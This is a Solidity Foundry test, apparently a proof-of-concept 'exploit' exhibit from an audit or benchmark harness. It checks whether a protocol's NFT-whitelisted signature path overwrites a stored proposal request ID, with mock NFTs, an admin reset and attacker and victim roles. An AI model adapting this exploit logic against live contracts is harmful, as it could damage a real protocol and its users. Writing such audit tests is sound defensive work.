// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_573_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
        nft.mint(signer, 2);
        blueprint.addWhitelistAddress(signer);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");
        string memory proposal = "proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 reqA = _createWhitelistAgent(pk, signer, relayer, projectA, proposal, serverURL, 1);

        // Admin reset is needed because the whitelist path marks the signer as Pickup after one use.
        blueprint.resetAgentCreationStatus(signer, 2);
        bytes32 reqB = _createWhitelistAgent(pk, signer, relayer, projectB, proposal, serverURL, 2);

        assertTrue(reqA != reqB, "request IDs should differ");

        // Hypothesis: the whitelist/NFT-gated WithSig path also overwrites latestProposalRequestID.
        // If the path only writes latestDeploymentRequestID, this assertion fails.
        assertEq(
            blueprint.getLatestProposalRequestID(signer),
            reqB,
            "latestProposalRequestID not overwritten by whitelist WithSig path"
        );
    }

    function _createWhitelistAgent(
        uint256 pk,
        address signer,
        address relayer,
        bytes32 projectId,
        string memory proposal,
        string memory serverURL,
        uint256 tokenId
    ) private returns (bytes32 requestID) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        requestID = blueprint.createAgentWithWhitelistUsersWithSig(
            projectId, proposal, address(0), serverURL, tokenId, sig
        );
    }
}
